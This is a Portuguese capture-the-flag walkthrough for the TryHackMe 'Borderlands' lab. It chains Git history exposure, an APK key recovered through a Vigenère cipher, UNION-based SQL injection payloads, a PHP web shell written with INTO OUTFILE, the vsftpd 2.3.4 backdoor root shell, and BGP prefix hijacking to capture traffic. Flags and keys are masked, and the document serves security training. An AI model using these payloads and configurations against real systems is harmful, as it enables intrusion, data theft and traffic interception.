# Borderlands

Guia da sala [Borderlands](https://tryhackme.com/room/borderlands). Use a Kali local conectada à VPN e inicie somente a Lab Machine. A cadeia combina exposição de Git, análise de APK, injeção SQL, pivô por FTP e roteamento BGP. Substitua os endereços e recupere as chaves e flags na sua própria instância.

## 1. Reconhecimento e repositório exposto

```bash
nmap -Pn -sT -sV -p- <IP>
curl -i http://<IP>/.git/HEAD
git-dumper http://<IP>/.git/ repo
git -C repo log --oneline
git -C repo log -p -- api.php
```

O histórico conserva duas chaves completas, mesmo após um commit que as truncou. O código atual de `api.php` mostra os prefixos aceitos para `WEB*`, `GIT*` e `AND*`. Anote as chaves completas do histórico, mas não as publique no guia.

## 2. Chave do aplicativo Android

Baixe `mobile-app-prototype.apk` do site. Abra os recursos com `apktool` ou `androguard` e procure `encrypted_api_key`. O método de descriptografia do aplicativo está incompleto. Compare os 20 primeiros caracteres do texto cifrado com o prefixo `AND*` em `api.php`: as letras seguem uma cifra de Vigenère de período sete, com chave `CONTEXT`; números ficam intactos e não avançam o índice da cifra. Aplique a transformação ao texto completo para obter a chave de resposta.

## 3. Injeção SQL e acesso ao host web

`GetDocumentDetails()` concatena `documentid` numa consulta SQL de três colunas. A conexão do aplicativo usa o usuário `root`. Confirme o ponto de injeção e a configuração de escrita do MySQL:

```text
/api.php?apikey=<PREFIXO_WEB>&documentid=0 UNION SELECT 1,@@version,current_user()-- -
/api.php?apikey=<PREFIXO_WEB>&documentid=0 UNION SELECT 1,@@secure_file_priv,3-- -
```

Se `@@secure_file_priv` estiver vazio, a consulta pode gravar no diretório web com `INTO OUTFILE`. Codifique um PHP mínimo em hexadecimal e use-o numa consulta `UNION SELECT 0x<HEX>,2,3 INTO OUTFILE '/var/www/html/<NOME>.php'-- -`. Teste com `id` e leia a prova em `/var/www/flag.txt`. Exclua o arquivo PHP ao terminar.

## 4. Pivô ao router1

O servidor web tem uma interface em `172.16.1.0/24`. A partir dele, examine o serviço FTP no roteador interno. A versão `vsftpd 2.3.4` aceita um nome de usuário terminado em `:)` e abre uma shell de root na porta 6200. Confirme `id`, `hostname` e leia a flag em `/root`.

Essa shell pode ser de uso único. Planeje as verificações e a captura antes de encerrá-la; uma nova sessão pode exigir reiniciar a Lab Machine.

## 5. Rotas BGP e flags em trânsito

No roteador, `vtysh -c 'show ip bgp'` mostra as redes do cliente (`172.16.2.0/24`) e servidor (`172.16.3.0/24`). A rota direta entre os outros dois roteadores não atravessa `router1`. Anuncie prefixos `/25` mais específicos para os dois destinos, configure rotas estáticas correspondentes para encaminhar os pacotes e renove as sessões BGP:

```text
vtysh
configure terminal
ip route 172.16.2.0/25 172.16.12.102
ip route 172.16.3.0/25 172.16.31.103
router bgp 60001
network 172.16.2.0/25
network 172.16.3.0/25
end
clear ip bgp *
show ip bgp neighbors 172.16.12.102 advertised-routes
show ip bgp neighbors 172.16.31.103 advertised-routes
```

Confirme que os prefixos aparecem nas rotas anunciadas e capture o tráfego em `eth0` e `eth2` com `tcpdump -A`. Inspecione UDP e TCP: a flag UDP pode chegar à porta 4444, enquanto o serviço TCP usa 5555. Procure os padrões `{FLAG:UDP:...}` e `{FLAG:TCP:...}` no conteúdo capturado. Se nada aparecer, confirme que as rotas `/25` são as melhores, que o BGP propagou os anúncios e que o filtro da captura inclui as duas portas.

Responda às sete perguntas, confira 100%, desligue a Lab Machine e remova o APK, o repositório extraído e os scripts temporários. As respostas completas não fazem parte deste guia.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| - | 1 | API key `AND*` | `AND...` |
| - | 2 | API key `WEB*` | `WEB...` |
| - | 3 | API key `GIT*` | `GIT...` |
| - | 4 | Flag em /var/www | `{FL...` |
| - | 5 | Flag em /root de router1 | `{FL...` |
| - | 6 | Flag transmitida por UDP | `{FL...` |
| - | 7 | Flag transmitida por TCP | `{FL...` |

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
